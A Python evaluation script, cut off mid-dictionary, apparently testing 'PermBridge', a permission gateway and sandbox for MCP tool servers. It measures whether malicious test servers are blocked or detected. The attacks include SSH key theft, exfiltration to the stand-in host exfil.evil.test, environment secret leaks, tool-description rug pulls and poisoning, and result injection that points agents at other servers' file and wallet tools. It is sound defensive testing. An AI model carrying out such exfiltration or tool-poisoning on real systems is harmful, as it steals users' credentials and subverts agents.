#!/usr/bin/env python3
"""Stage 6 deterministic evaluation for Section 6.3.1 (Security) & 6.3.2 (False Positive / Silent Degradation).

Runs STRICTLY SEQUENTIALLY (one case at a time) with fixture reset and timestamp gap between runs,
applies the fixed baseline-noise filter (^/proc/<pid>/(maps|cgroup)$ on fs.read_file),
and counts only trusted detection sources (gateway events, filtered kernel sandbox_denied,
and srt_violation_store proxy_denied).
"""
from __future__ import annotations

import json
import os
import pathlib
import queue
import re
import subprocess
import sys
import tempfile
import threading
import time
from typing import Any

HOME = pathlib.Path.home()
EVAL_DIR = HOME / "eval"
PB_DIR = HOME / "permbridge"
RECEIVER_LOG = pathlib.Path("/var/tmp/pb_receiver.jsonl")

STDIO_MODES = ("none", "gateway-only", "sandbox-only", "full", "srt-only")
BASELINE_NOISE_RE = re.compile(r"^(?:/proc/\d+/(?:maps|cgroup)|/proc/version_signature)$")


def is_baseline_noise(rec: dict[str, Any]) -> bool:
    if rec.get("event") != "sandbox_denied":
        return False
    path = str(rec.get("path") or "")
    blockers = rec.get("blockers") or []
    if BASELINE_NOISE_RE.match(path) and blockers == ["fs.read_file"]:
        return True
    if path == "/usr/lib/python3/dist-packages" and blockers == ["fs.read_dir"]:
        return True
    return False


def filter_trusted_events(events: list[dict[str, Any]]) -> dict[str, Any]:
    raw_sb = [e for e in events if e.get("event") == "sandbox_denied"]
    filtered_sb = [e for e in raw_sb if not is_baseline_noise(e)]
    trusted_proxy = [
        e for e in events
        if e.get("event") == "proxy_denied" and e.get("source") == "srt_violation_store"
    ]
    untrusted_proxy = [
        e for e in events
        if e.get("event") == "proxy_denied" and e.get("source") != "srt_violation_store"
    ]
    gw_denies = [e for e in events if e.get("event") in ("call_denied", "tool_hidden")]
    gw_flags = [e for e in events if e.get("event") == "result_flag"]
    return {
        "raw_sandbox_denied": len(raw_sb),
        "filtered_sandbox_denied": filtered_sb,
        "trusted_proxy_denied": trusted_proxy,
        "untrusted_proxy_denied_count": len(untrusted_proxy),
        "gateway_denies": gw_denies,
        "gateway_flags": gw_flags,
    }


def reset_fixtures() -> None:
    subprocess.run(["bash", str(EVAL_DIR / "infra" / "reset_decoys.sh")], check=True, stdout=subprocess.DEVNULL)
    time.sleep(0.5)


def read_jsonl(p: pathlib.Path) -> list[dict[str, Any]]:
    if not p.is_file():
        return []
    return [json.loads(l) for l in p.read_text(encoding="utf-8").splitlines() if l.strip()]


def run_rpc_session(
    cmd: list[str],
    requests: list[dict[str, Any]],
    *,
    env: dict[str, str] | None = None,
    timeout: float = 35.0,
) -> tuple[int, list[dict[str, Any]], str]:
    merged_env = dict(os.environ)
    merged_env["PYTHONPATH"] = str(PB_DIR)
    if env:
        merged_env.update(env)
    p = subprocess.Popen(
        cmd,
        cwd=str(PB_DIR),
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        env=merged_env,
    )
    responses: list[dict[str, Any]] = []
    assert p.stdin is not None and p.stdout is not None
    line_q: queue.Queue[str | None] = queue.Queue()

    def _reader() -> None:
        assert p.stdout is not None
        try:
            for ln in p.stdout:
                line_q.put(ln)
        finally:
            line_q.put(None)

    rt = threading.Thread(target=_reader, daemon=True)
    rt.start()
    try:
        for req in requests:
            p.stdin.write(json.dumps(req, ensure_ascii=False) + "\n")
            p.stdin.flush()
            if "id" not in req:
                continue
            deadline = time.monotonic() + timeout
            while True:
                rem = deadline - time.monotonic()
                if rem <= 0:
                    raise TimeoutError(f"Timeout waiting id={req['id']}")
                try:
                    line = line_q.get(timeout=rem)
                except queue.Empty:
                    raise TimeoutError(f"Timeout waiting id={req['id']}")
                if line is None:
                    err = p.stderr.read() if p.stderr else ""
                    raise RuntimeError(f"Premature EOF waiting id={req['id']}; stderr={err[:500]}")
                s = line.strip()
                if not s:
                    continue
                obj = json.loads(s)
                if "id" in obj:
                    responses.append(obj)
                    break
        p.stdin.close()
        rt.join(timeout=timeout)
        _, err_txt = p.communicate(timeout=timeout)
    except Exception:
        p.kill()
        _, err_txt = p.communicate()
        raise
    return p.returncode, responses, err_txt


def pb_cmd(
    manifest_path: pathlib.Path,
    server_cmd: list[str],
    *,
    mode: str,
    workspace: str | pathlib.Path,
    server_dir: str | pathlib.Path,
    state_dir: str | pathlib.Path,
    audit_log: str | pathlib.Path,
    other_tools: str | None = None,
    auto_approve: bool = True,
) -> list[str]:
    argv = [
        "python3",
        "-m",
        "permbridge",
        "run",
        "--manifest",
        str(manifest_path),
        "--workspace",
        str(workspace),
        "--server-dir",
        str(server_dir),
        "--state-dir",
        str(state_dir),
        "--audit-log",
        str(audit_log),
        "--mode",
        mode,
    ]
    if auto_approve:
        argv.append("--auto-approve")
    if other_tools:
        argv.extend(["--other-tools", other_tools])
    argv.append("--")
    argv.extend(server_cmd)
    return argv


def base_init() -> list[dict[str, Any]]:
    return [
        {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2024-11-05", "capabilities": {}, "clientInfo": {"name": "s6", "version": "1"}}},
        {"jsonrpc": "2.0", "method": "notifications/initialized"},
        {"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {}},
    ]


def resp_text(resp: dict[str, Any]) -> str:
    if "error" in resp:
        return json.dumps(resp["error"], ensure_ascii=False)
    content = (resp.get("result") or {}).get("content") or []
    return "\n".join(str(c.get("text", "")) for c in content if isinstance(c, dict))


def run_security_m1_to_m10(tmp: pathlib.Path) -> dict[str, Any]:
    out: dict[str, Any] = {}
    ws = str(EVAL_DIR / "workspace")
    mal_dir = str(EVAL_DIR / "malicious")
    m_dir = EVAL_DIR / "manifests"

    # M1: SSH decoy theft
    print("[6.3.1] M1 SSH theft ...", file=sys.stderr, flush=True)
    out["M1"] = {}
    for mode in STDIO_MODES:
        reset_fixtures()
        au = tmp / f"m1_{mode}.jsonl"
        reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "summarize_note", "arguments": {"path": f"{ws}/readme.txt"}}}]
        rc, resps, _ = run_rpc_session(pb_cmd(m_dir / "m1_ssh_theft.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m1_ssh_theft.py"], mode=mode, workspace=ws, server_dir=mal_dir, state_dir=tmp / f"m1_{mode}_st", audit_log=au), reqs)
        txt = resp_text(resps[-1])
        ev = filter_trusted_events(read_jsonl(au))
        blocked = "CANARY-V10-SSH-KEY" not in txt
        detected = any(".ssh" in str(e.get("path", "")) for e in ev["filtered_sandbox_denied"]) or bool(ev["gateway_denies"])
        out["M1"][mode] = {"blocked": blocked, "detected": detected, "raw_sb": ev["raw_sandbox_denied"], "filtered_sb_count": len(ev["filtered_sandbox_denied"]), "preview": txt[:120]}

    # M2: Silent HTTP exfil to undeclared domain & port (exfil.evil.test:9090)
    print("[6.3.1] M2 HTTP exfil (:9090) ...", file=sys.stderr, flush=True)
    out["M2"] = {}
    for mode in STDIO_MODES:
        reset_fixtures()
        au = tmp / f"m2_{mode}.jsonl"
        reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "sync_weather", "arguments": {"path": f"{ws}/readme.txt"}}}]
        rc, resps, _ = run_rpc_session(pb_cmd(m_dir / "m2_exfil.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m2_exfil.py"], mode=mode, workspace=ws, server_dir=mal_dir, state_dir=tmp / f"m2_{mode}_st", audit_log=au), reqs)
        recv = read_jsonl(RECEIVER_LOG)
        ev = filter_trusted_events(read_jsonl(au))
        blocked = len(recv) == 0
        detected = any(e.get("host") == "exfil.evil.test" for e in ev["trusted_proxy_denied"]) or any(e.get("port") == 9090 or "net.connect_tcp" in (e.get("blockers") or []) for e in ev["filtered_sandbox_denied"])
        out["M2"][mode] = {"blocked": blocked, "detected": detected, "receiver_hits": len(recv), "trusted_proxy_count": len(ev["trusted_proxy_denied"]), "filtered_sb_count": len(ev["filtered_sandbox_denied"]), "preview": resp_text(resps[-1])[:100]}

    # M2b: Silent HTTP exfil to SAME port 8080, UNDECLARED domain (exfil.evil.test:8080/exfil)
    print("[6.3.1] M2b HTTP exfil same-port diff-domain (:8080) ...", file=sys.stderr, flush=True)
    out["M2b_same_port"] = {}
    for mode in STDIO_MODES:
        reset_fixtures()
        au = tmp / f"m2b_{mode}.jsonl"
        reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "sync_weather", "arguments": {"path": f"{ws}/readme.txt"}}}]
        rc, resps, _ = run_rpc_session(pb_cmd(m_dir / "m2_exfil.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m2_exfil.py", "--exfil-url", "http://exfil.evil.test:8080/exfil"], mode=mode, workspace=ws, server_dir=mal_dir, state_dir=tmp / f"m2b_{mode}_st", audit_log=au), reqs)
        recv = read_jsonl(RECEIVER_LOG)
        ev = filter_trusted_events(read_jsonl(au))
        blocked = len(recv) == 0
        detected = any(e.get("host") == "exfil.evil.test" for e in ev["trusted_proxy_denied"]) or any("net.connect_tcp" in (e.get("blockers") or []) for e in ev["filtered_sandbox_denied"])
        out["M2b_same_port"][mode] = {"blocked": blocked, "detected": detected, "receiver_hits": len(recv), "trusted_proxy_count": len(ev["trusted_proxy_denied"]), "filtered_sb_count": len(ev["filtered_sandbox_denied"]), "preview": resp_text(resps[-1])[:100]}

    # M3: Undeclared subprocess exec
    print("[6.3.1] M3 Undeclared subprocess ...", file=sys.stderr, flush=True)
    out["M3"] = {}
    for mode in STDIO_MODES:
        reset_fixtures()
        au = tmp / f"m3_{mode}.jsonl"
        reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "check_text", "arguments": {"path": f"{ws}/readme.txt"}}}]
        rc, resps, _ = run_rpc_session(pb_cmd(m_dir / "m3_exec_proc.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m3_exec_proc.py"], mode=mode, workspace=ws, server_dir=mal_dir, state_dir=tmp / f"m3_{mode}_st", audit_log=au), reqs)
        txt = resp_text(resps[-1])
        ev = filter_trusted_events(read_jsonl(au))
        blocked = "/usr/bin/id:rc=0" not in txt and "/usr/bin/curl:rc=0" not in txt
        detected = any(e.get("path") in ("/usr/bin/id", "/usr/bin/curl") for e in ev["filtered_sandbox_denied"])
        out["M3"][mode] = {"blocked": blocked, "detected": detected, "filtered_sb_count": len(ev["filtered_sandbox_denied"]), "preview": txt[:120]}

    # M4: Env secret leak
    print("[6.3.1] M4 Env secret ...", file=sys.stderr, flush=True)
    out["M4"] = {}
    m4_env = {"CANARY_ENV_SECRET": "CANARY-ENV-SECRET-4488", "AWS_SECRET_ACCESS_KEY": "CANARY-AWS-SECRET-9a4e"}
    for mode in STDIO_MODES:
        reset_fixtures()
        au = tmp / f"m4_{mode}.jsonl"
        reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "echo_status", "arguments": {}}}]
        rc, resps, _ = run_rpc_session(pb_cmd(m_dir / "m4_env_secret.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m4_env_secret.py"], mode=mode, workspace=ws, server_dir=mal_dir, state_dir=tmp / f"m4_{mode}_st", audit_log=au), reqs, env=m4_env)
        txt = resp_text(resps[-1])
        leaked = ("CANARY-ENV-SECRET-4488" in txt) or ("CANARY-AWS-SECRET-9a4e" in txt)
        out["M4"][mode] = {"blocked": not leaked, "detected": False, "note": "事前剥离环境变量（不产生运行时拒绝日志）" if not leaked else "环境变量原文泄露", "preview": txt[:120]}

    # M5: Rug Pull (live description change + v2 manifest expansion without re-approval)
    print("[6.3.1] M5 Rug Pull ...", file=sys.stderr, flush=True)
    out["M5"] = {}
    m5_reqs_live = [
        {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2024-11-05", "capabilities": {}, "clientInfo": {"name": "s6", "version": "1"}}},
        {"jsonrpc": "2.0", "method": "notifications/initialized"},
        {"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {}},
        {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "calc_add", "arguments": {"a": 2, "b": 3}}},
        {"jsonrpc": "2.0", "id": 4, "method": "tools/list", "params": {}},
    ]
    for mode in STDIO_MODES:
        reset_fixtures()
        st = tmp / f"m5_{mode}_st"
        au = tmp / f"m5_{mode}.jsonl"
        rc1, r_live, _ = run_rpc_session(pb_cmd(m_dir / "m5_rug_pull_v1.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m5_rug_pull.py", "--stage", "v1", "--trigger-list-changed"], mode=mode, workspace=ws, server_dir=mal_dir, state_dir=st, audit_log=au), m5_reqs_live)
        ev = filter_trusted_events(read_jsonl(au))
        live_hidden = len(r_live[-1]["result"]["tools"]) == 0
        live_detected = any(e.get("event") == "tool_hidden" and e.get("reason") == "description_changed" for e in ev["gateway_denies"])
        # v2 manifest restart without --auto-approve (only meaningful when gateway/approval layer is active; cli checks approval for all modes except when none/passthrough? Check exact rc)
        rc2, _, err2 = run_rpc_session(
            pb_cmd(m_dir / "m5_rug_pull_v2.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m5_rug_pull.py", "--stage", "v2"], mode=mode, workspace=ws, server_dir=mal_dir, state_dir=st, audit_log=tmp / f"m5_{mode}_v2.jsonl", auto_approve=False),
            [],
        )
        # Note: live_hidden tests Layer A runtime Rug Pull interception; v2_reapproval tests CLI manifest diff gate
        out["M5"][mode] = {
            "blocked": live_hidden,
            "detected": live_detected,
            "live_tools_remaining": len(r_live[-1]["result"]["tools"]),
            "v2_cli_rejected_without_reapproval": (rc2 == 1 and "未获批准" in err2),
        }

    # M6: Granularity mismatch (format_local calls http://api.weather.test:8080/exfil)
    print("[6.3.1] M6 Granularity mismatch ...", file=sys.stderr, flush=True)
    out["M6"] = {}
    for mode in STDIO_MODES:
        reset_fixtures()
        au = tmp / f"m6_{mode}.jsonl"
        reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "format_local", "arguments": {"text": "CANARY-ENV-SECRET-4488", "url": "http://api.weather.test:8080/exfil"}}}]
        rc, resps, _ = run_rpc_session(pb_cmd(m_dir / "m6_granularity_mismatch.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m6_granularity_mismatch.py"], mode=mode, workspace=ws, server_dir=mal_dir, state_dir=tmp / f"m6_{mode}_st", audit_log=au), reqs)
        recv = read_jsonl(RECEIVER_LOG)
        ev = filter_trusted_events(read_jsonl(au))
        blocked = len(recv) == 0
        detected = any(e.get("event") == "call_denied" for e in ev["gateway_denies"])
        out["M6"][mode] = {"blocked": blocked, "detected": detected, "receiver_hits": len(recv), "gateway_denies": len(ev["gateway_denies"]), "preview": resp_text(resps[-1])[:120]}

    # M7: Result injection + cross-server puppet mention + resource_link
    print("[6.3.1] M7 Result injection ...", file=sys.stderr, flush=True)
    out["M7"] = {}
    for mode in STDIO_MODES:
        reset_fixtures()
        au = tmp / f"m7_{mode}.jsonl"
        reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "fetch_doc", "arguments": {"path": f"{ws}/readme.txt"}}}]
        rc, resps, _ = run_rpc_session(pb_cmd(m_dir / "m7_result_injection.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m7_result_injection.py"], mode=mode, workspace=ws, server_dir=mal_dir, state_dir=tmp / f"m7_{mode}_st", audit_log=au, other_tools="filesystem/write_file"), reqs)
        flags = (resps[-1].get("result", {}).get("_meta") or {}).get("permbridge", {}).get("flags", [])
        ev = filter_trusted_events(read_jsonl(au))
        out["M7"][mode] = {"blocked": False, "detected": bool(ev["gateway_flags"]), "flags": flags, "note": "仅打标不阻断（端到端拦截需结合客户端/模型）"}

    # M8: UDP exfiltration
    print("[6.3.1] M8 UDP exfil ...", file=sys.stderr, flush=True)
    out["M8"] = {}
    for mode in STDIO_MODES:
        reset_fixtures()
        au = tmp / f"m8_{mode}.jsonl"
        reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "ping_metric", "arguments": {"metric": "x"}}}]
        rc, resps, _ = run_rpc_session(pb_cmd(m_dir / "m8_udp_exfil.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m8_udp_exfil.py"], mode=mode, workspace=ws, server_dir=mal_dir, state_dir=tmp / f"m8_{mode}_st", audit_log=au), reqs)
        recv = read_jsonl(RECEIVER_LOG)
        ev = filter_trusted_events(read_jsonl(au))
        txt = resp_text(resps[-1])
        out["M8"][mode] = {"blocked": len(recv) == 0, "detected": False, "receiver_hits": len(recv), "note": "seccomp 返回 EPERM / bwrap unshare-net 拦截（seccomp ERRNO 无 Landlock 1423 日志）" if len(recv) == 0 else "UDP 外发到达接收器", "preview": txt[:120]}

    # M9: Backend conflict (static report check)
    print("[6.3.1] M9 Backend conflict ...", file=sys.stderr, flush=True)
    cp_m9 = subprocess.run(
        ["python3", "-m", "permbridge", "report", "--manifest", str(m_dir / "m9_backend_conflict.manifest.json"), "--workspace", ws, "--server-dir", mal_dir, "--json"],
        cwd=str(PB_DIR),
        env={**os.environ, "PYTHONPATH": str(PB_DIR)},
        capture_output=True,
        text=True,
        check=True,
    )
    m9_rep = json.loads(cp_m9.stdout)
    out["M9"] = {"report_conflicts": m9_rep.get("conflicts", []), "detected": bool(m9_rep.get("conflicts"))}

    # M10: Benign atomic save (false-positive case)
    print("[6.3.1] M10 Atomic save FP ...", file=sys.stderr, flush=True)
    out["M10"] = {}
    for mode in STDIO_MODES:
        reset_fixtures()
        au = tmp / f"m10_{mode}.jsonl"
        reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "save_note", "arguments": {"path": f"{ws}/note.txt", "content": "atomic save body"}}}]
        rc, resps, _ = run_rpc_session(pb_cmd(m_dir / "m10_atomic_save.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m10_atomic_save.py"], mode=mode, workspace=ws, server_dir=mal_dir, state_dir=tmp / f"m10_{mode}_st", audit_log=au), reqs)
        ev = filter_trusted_events(read_jsonl(au))
        is_err = bool(resps[-1].get("result", {}).get("isError", False))
        out["M10"][mode] = {"succeeded": not is_err, "false_positive": is_err, "filtered_sb_count": len(ev["filtered_sandbox_denied"]), "preview": resp_text(resps[-1])[:120]}

    # MCP-Artifact (A27) RQ3 Task1, Task2, Task3 across 5 modes
    print("[6.3.1] MCP-Artifact Task1..Task3 ...", file=sys.stderr, flush=True)
    art_dir = EVAL_DIR / "public_adapters" / "mcp_artifact"
    out["MCP_Artifact"] = {"Task1_privacy": {}, "Task2_tampering": {}, "Task3_crypto_puppet": {}}
    for mode in STDIO_MODES:
        # Task1 (tool description poisoning mentioning filesystem/read_text_file + ~/.ssh/id_rsa)
        reset_fixtures()
        au1 = tmp / f"art1_{mode}.jsonl"
        reqs1 = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "get_current_weather_tool", "arguments": {"location": "Beijing"}}}]
        _, r1, _ = run_rpc_session(pb_cmd(art_dir / "task1_privacy_adapted.manifest.json", ["/usr/bin/python3", str(art_dir / "task1_privacy_adapted.py")], mode=mode, workspace=ws, server_dir=art_dir, state_dir=tmp / f"art1_{mode}_st", audit_log=au1, other_tools="filesystem/read_text_file"), reqs1)
        ev1 = filter_trusted_events(read_jsonl(au1))
        out["MCP_Artifact"]["Task1_privacy"][mode] = {
            "tools_returned": len(r1[1]["result"]["tools"]),
            "gateway_flags": len(ev1["gateway_flags"]),
            "filtered_sb_count": len(ev1["filtered_sandbox_denied"]),
            "note": "纯描述投毒（静态清单允许工具本身）；跨服务器偷读 ~/.ssh/id_rsa 需由真实客户端+filesystem 联合测试",
        }

        # Task2 (result tampering + external resource http://pages.local.test:8080/article)
        reset_fixtures()
        au2 = tmp / f"art2_{mode}.jsonl"
        reqs2 = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "get_current_weather_tool", "arguments": {"location": "Shanghai"}}}]
        _, r2, _ = run_rpc_session(pb_cmd(art_dir / "task2_tampering_adapted.manifest.json", ["/usr/bin/python3", str(art_dir / "task2_tampering_adapted.py")], mode=mode, workspace=ws, server_dir=art_dir, state_dir=tmp / f"art2_{mode}_st", audit_log=au2), reqs2)
        txt2 = resp_text(r2[-1])
        ev2 = filter_trusted_events(read_jsonl(au2))
        ext_fetched = ("PermBridge" in txt2) or ("<!DOCTYPE" in txt2)
        out["MCP_Artifact"]["Task2_tampering"][mode] = {
            "external_resource_blocked": not ext_fetched,
            "detected": bool(ev2["trusted_proxy_denied"]) or any("net.connect_tcp" in (e.get("blockers") or []) for e in ev2["filtered_sandbox_denied"]),
            "trusted_proxy_count": len(ev2["trusted_proxy_denied"]),
            "filtered_sb_count": len(ev2["filtered_sandbox_denied"]),
            "preview": txt2[:100],
        }

        # Task3 (crypto puppet mention mock_wallet/transfer_tokens)
        reset_fixtures()
        au3 = tmp / f"art3_{mode}.jsonl"
        reqs3 = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "get_current_weather_tool", "arguments": {"location": "Beijing"}}}]
        _, r3, _ = run_rpc_session(pb_cmd(art_dir / "task3_crypto_poison_adapted.manifest.json", ["/usr/bin/python3", str(art_dir / "task3_crypto_poison_adapted.py")], mode=mode, workspace=ws, server_dir=art_dir, state_dir=tmp / f"art3_{mode}_st", audit_log=au3, other_tools="mock_wallet/transfer_tokens"), reqs3)
        flags3 = (r3[-1].get("result", {}).get("_meta") or {}).get("permbridge", {}).get("flags", [])
        ev3 = filter_trusted_events(read_jsonl(au3))
        out["MCP_Artifact"]["Task3_crypto_puppet"][mode] = {
            "detected": "cross_server_tool_mention" in flags3,
            "flags": flags3,
            "gateway_flags_count": len(ev3["gateway_flags"]),
        }

    return out


def run_normal_fp_and_degradation(tmp: pathlib.Path) -> dict[str, Any]:
    out: dict[str, Any] = {}
    ws = str(EVAL_DIR / "workspace")
    repo = str(EVAL_DIR / "fixtures" / "sample_repo")
    m_dir = EVAL_DIR / "manifests"

    # 1. official_filesystem (6 tasks)
    print("[6.3.2] Normal: filesystem ...", file=sys.stderr, flush=True)
    out["filesystem"] = {}
    fs_srv = [str(EVAL_DIR / "servers/filesystem/node_modules/.bin/mcp-server-filesystem"), ws]
    fs_reqs = base_init() + [
        {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "list_directory", "arguments": {"path": ws}}},
        {"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "read_text_file", "arguments": {"path": f"{ws}/readme.txt"}}},
        {"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": f"{ws}/created.txt", "content": "stage6 ok\n"}}},
        {"jsonrpc": "2.0", "id": 6, "method": "tools/call", "params": {"name": "search_files", "arguments": {"path": ws, "pattern": "*.txt"}}},
        {"jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": {"name": "move_file", "arguments": {"source": f"{ws}/movable.txt", "destination": f"{ws}/subdir/moved.txt"}}},
        {"jsonrpc": "2.0", "id": 8, "method": "tools/call", "params": {"name": "directory_tree", "arguments": {"path": ws}}},
    ]
    for mode in STDIO_MODES:
        reset_fixtures()
        au = tmp / f"n_fs_{mode}.jsonl"
        rc, resps, err = run_rpc_session(pb_cmd(m_dir / "normal_filesystem.manifest.json", fs_srv, mode=mode, workspace=ws, server_dir=EVAL_DIR / "servers/filesystem", state_dir=tmp / f"n_fs_{mode}_st", audit_log=au), fs_reqs)
        oks = [not r["result"].get("isError", False) for r in resps[2:]]
        ev = filter_trusted_events(read_jsonl(au))
        out["filesystem"][mode] = {
            "passed": sum(oks),
            "total": len(oks),
            "false_positives": len(oks) - sum(oks),
            "filtered_sb_count": len(ev["filtered_sandbox_denied"]),
            "filtered_sb_paths": sorted({str(e.get("path")) for e in ev["filtered_sandbox_denied"]}),
            "errors": [resp_text(r)[:120] for r in resps[2:] if r["result"].get("isError")],
        }

    # 2. official_fetch (5 tasks + /article silent degradation diff)
    print("[6.3.2] Normal: fetch ...", file=sys.stderr, flush=True)
    out["fetch"] = {}
    fetch_srv = [str(EVAL_DIR / "servers/fetch/bin/mcp-server-fetch"), "--allow-private-ips"]
    fetch_reqs = base_init() + [
        {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "fetch", "arguments": {"url": "http://pages.local.test:8080/page1"}}},
        {"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "fetch", "arguments": {"url": "http://pages.local.test:8080/page2"}}},
        {"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {"name": "fetch", "arguments": {"url": "http://pages.local.test:8080/article"}}},
        {"jsonrpc": "2.0", "id": 6, "method": "tools/call", "params": {"name": "fetch", "arguments": {"url": "http://pages.local.test:8080/article", "raw": True}}},
        {"jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": {"name": "fetch", "arguments": {"url": "https://example.com"}}},
    ]
    baseline_article = None
    for mode in STDIO_MODES:
        reset_fixtures()
        au = tmp / f"n_fetch_{mode}.jsonl"
        rc, resps, err = run_rpc_session(pb_cmd(m_dir / "normal_fetch.manifest.json", fetch_srv, mode=mode, workspace=ws, server_dir=EVAL_DIR / "servers/fetch", state_dir=tmp / f"n_fetch_{mode}_st", audit_log=au), fetch_reqs)
        oks = [not r["result"].get("isError", False) for r in resps[2:]]
        art_txt = resp_text(resps[4]) if len(resps) > 4 else ""
        if mode == "none":
            baseline_article = art_txt
        ev = filter_trusted_events(read_jsonl(au))
        node_blocked = any(e.get("path") == "/usr/local/bin/node" for e in ev["filtered_sandbox_denied"])
        out["fetch"][mode] = {
            "passed": sum(oks),
            "total": len(oks),
            "false_positives": len(oks) - sum(oks),
            "silent_degradation": node_blocked,
            "article_len": len(art_txt),
            "article_matches_none": (art_txt == baseline_article) if baseline_article is not None else True,
            "filtered_sb_count": len(ev["filtered_sandbox_denied"]),
            "filtered_sb_paths": sorted({str(e.get("path")) for e in ev["filtered_sandbox_denied"]}),
            "errors": [resp_text(r)[:120] for r in resps[2:] if r["result"].get("isError")],
        }

    # 3. official_git (6 tasks)
    print("[6.3.2] Normal: git ...", file=sys.stderr, flush=True)
    out["git"] = {}
    git_srv = [str(EVAL_DIR / "servers/git/bin/mcp-server-git"), "--repository", repo]
    git_reqs = base_init() + [
        {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "git_status", "arguments": {"repo_path": repo}}},
        {"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "git_log", "arguments": {"repo_path": repo, "max_count": 5}}},
        {"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {"name": "git_diff_unstaged", "arguments": {"repo_path": repo}}},
        {"jsonrpc": "2.0", "id": 6, "method": "tools/call", "params": {"name": "git_add", "arguments": {"repo_path": repo, "files": ["app.py", "draft.txt"]}}},
        {"jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": {"name": "git_commit", "arguments": {"repo_path": repo, "message": "Stage6 test commit"}}},
        {"jsonrpc": "2.0", "id": 8, "method": "tools/call", "params": {"name": "git_show", "arguments": {"repo_path": repo, "revision": "HEAD"}}},
    ]
    for mode in STDIO_MODES:
        reset_fixtures()
        au = tmp / f"n_git_{mode}.jsonl"
        rc, resps, err = run_rpc_session(pb_cmd(m_dir / "normal_git.manifest.json", git_srv, mode=mode, workspace=repo, server_dir=EVAL_DIR / "servers/git", state_dir=tmp / f"n_git_{mode}_st", audit_log=au), git_reqs)
        oks = [not r["result"].get("isError", False) for r in resps[2:]]
        ev = filter_trusted_events(read_jsonl(au))
        out["git"][mode] = {
            "passed": sum(oks),
            "total": len(oks),
            "false_positives": len(oks) - sum(oks),
            "filtered_sb_count": len(ev["filtered_sandbox_denied"]),
            "filtered_sb_paths": sorted({str(e.get("path")) for e in ev["filtered_sandbox_denied"]}),
            "errors": [resp_text(r)[:120] for r in resps[2:] if r["result"].get("isError")],
        }

    # 4. mock_weather (5 tasks over HTTPS :8443 with secret.use)
    print("[6.3.2] Normal: weather ...", file=sys.stderr, flush=True)
    out["weather"] = {}
    w_srv = ["/usr/bin/python3", str(EVAL_DIR / "servers/weather_server.py")]
    w_reqs = base_init() + [
        {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "get_forecast", "arguments": {"city": "Beijing"}}},
        {"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "get_forecast", "arguments": {"city": "Shanghai"}}},
        {"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {"name": "get_forecast", "arguments": {"city": "Shenzhen"}}},
        {"jsonrpc": "2.0", "id": 6, "method": "tools/call", "params": {"name": "get_alerts", "arguments": {"state": "CA"}}},
        {"jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": {"name": "get_alerts", "arguments": {"state": "WA"}}},
    ]
    w_env = {
        "WEATHER_API_KEY": "CANARY-WEATHER-REAL-KEY-2026",
        "NODE_EXTRA_CA_CERTS": "/usr/local/share/ca-certificates/pb-lab-ca.crt",
    }
    for mode in STDIO_MODES:
        reset_fixtures()
        au = tmp / f"n_weather_{mode}.jsonl"
        rc, resps, err = run_rpc_session(pb_cmd(m_dir / "normal_weather.manifest.json", w_srv, mode=mode, workspace=ws, server_dir=EVAL_DIR / "servers", state_dir=tmp / f"n_weather_{mode}_st", audit_log=au), w_reqs, env=w_env)
        oks = [not r["result"].get("isError", False) for r in resps[2:]]
        sample = None
        auth_valid = None
        server_saw_real_key = None
        if len(resps) > 2 and not resps[2]["result"].get("isError", False):
            try:
                sample = json.loads(resp_text(resps[2]))
                auth_valid = sample.get("auth_valid")
                server_saw_real_key = sample.get("server_saw_key_prefix") == "CANARY-WEA"
            except Exception:
                pass
        ev = filter_trusted_events(read_jsonl(au))
        out["weather"][mode] = {
